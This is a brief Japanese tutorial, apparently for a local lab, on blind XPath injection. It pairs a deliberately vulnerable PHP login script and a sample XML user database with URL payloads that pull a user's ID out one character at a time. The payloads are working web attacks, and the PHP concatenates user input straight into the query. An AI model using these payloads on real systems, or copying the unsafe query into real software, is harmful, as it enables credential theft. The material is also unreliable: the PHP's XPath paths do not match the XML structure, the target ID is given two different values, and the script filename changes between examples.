# XPathインジェクション/XPath Injection 2

Blind Xpath インジェクション

## 脆弱なソースコード(php)

```
<form method="get" action="">usage:?user=user1&pass=pass<br>
<br>
Please login<br>
username<input name="user" type="text" value=""><br>
password<input name="pass" type="password" value=""><br>
<input type="submit" value="login">
</form>

<?php
$doc = new DOMDocument;
$doc->load('xpath-account.xml');

$xpath = new DOMXPath($doc);

if($user=filter_input(INPUT_GET, 'user')){
    $nodelist = $xpath->query('/account/user[name="'.$user.'" and password="'.filter_input(INPUT_GET, 'pass').'"]');
    if ($nodelist->length) {
        echo "Login Successful!<br>";
        echo "User <b>" .$user. "</b> is login";
    } else {
        echo "username or password is wrong".PHP_EOL;
    }
}else{
    echo ('username and password required');
}
?>

```

## 読み込まれるXMLデータベース

```
<?xml version="1.0" encoding="UTF-8"?>
<UserInfo>
 <User>
<ID>yamada@abcde.co.jp</ID>
<Password>taro1234</Password>
<Name>山田太郎</Name>
<NickName>Taro太郎</NickName>
<Address>東京都品川区・・・</Address>
</User>
<User>
<ID>j_taka@fghijk.com</ID>
<Password>j_taka7777</Password>
<Name>高橋次郎</Name>
<NickName>Jiro次郎</NickName>
<Address>東京都渋谷区・・・</Address>
</User>
<User>
<ID>hana_suzu@lmno.com</ID>
<Password>hnkszk5678</Password>
<Name>鈴木花子</Name>
<NickName>Hanako花子</NickName>
<Address>東京都新宿区・・・</Address>
</User>
</UserInfo>


```

## 攻撃方法

### Userの1番最初に見つかったノードの2番目のノード`<ID>yamada@xxe.tokyo</ID>`の内容の長さが16かどうか

16文字だとログインに成功する

`/xpath-02.php?user="+or+string-length(//User[position()=1]/child::node()[position()=2])=16+or+""="&pass=`

## Userの1番最初に見つかったノードの2番目のノード`<ID>yamada@abcde.co.jp</ID>`の先頭一文字目が`y`だとログインに成功する

`/xpath-01.php?user=" or substring((//User[position()=1]/child::node()[position()=2]),1,1)='y' or ""="&pass=`

## 最終的に全文字取りだし

`http://localhost:9001/xpath-02.php?user=%22%20or%20substring((//User[position()=1]/child::node()[position()=2]),1,16)=%27yamada@xxe.tokyo%27%20or%20%22%22=%22&pass=`